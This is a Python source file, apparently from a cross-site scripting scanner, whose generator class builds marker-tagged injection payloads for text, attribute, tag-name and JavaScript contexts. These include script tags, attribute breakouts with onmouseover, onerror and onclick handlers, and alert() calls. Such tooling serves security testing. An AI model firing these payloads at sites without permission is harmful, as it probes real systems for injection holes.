# payload_generator.py
import random
import string
import html

class PayloadGenerator:
    """
    Produces payloads for different injection contexts.
    Required contexts include: 'text', 'attr-value', 'attr-name'.
    Additional contexts supported: 'tag-name', 'js'.
    """

    def __init__(self, marker_len: int = 6):
        self.marker_len = marker_len

    def _rand(self, n=None):
        n = n or self.marker_len
        return ''.join(random.choice(string.ascii_letters) for _ in range(n))

    def make_marker(self) -> str:
        return "M" + self._rand()

    def payloads_for(self, context: str, marker: str = None):
        if marker is None:
            marker = self.make_marker()

        if context == 'text':
            return [
                f"<script>window.{marker}=1</script>",
                f"<b>{marker}</b>",
                f"<!--{marker}-->{marker}"
            ]

        if context == 'attr-value':
            return [
                f"\" onmouseover=\"window.{marker}=1\" x=\"",
                f"' onerror='window.{marker}=1' x='",
                f"';alert('{marker}');//"
            ]

        if context == 'attr-name':
            # payloads that, if reflected verbatim, can appear as an attribute name
            return [
                f"{marker}=1",
                f"{marker} onclick=alert(1)",
                f"{marker}='x' onclick=window.{marker}=1"
            ]

        if context == 'tag-name':
            return [f"<{marker}></{marker}>", f"</{marker}><{marker}>"]

        if context == 'js':
            return [f"window.{marker}=1;", f"/*{marker}*/;alert('{marker}');"]

        # fallback
        return [f"<script>window.{marker}=1</script>"]
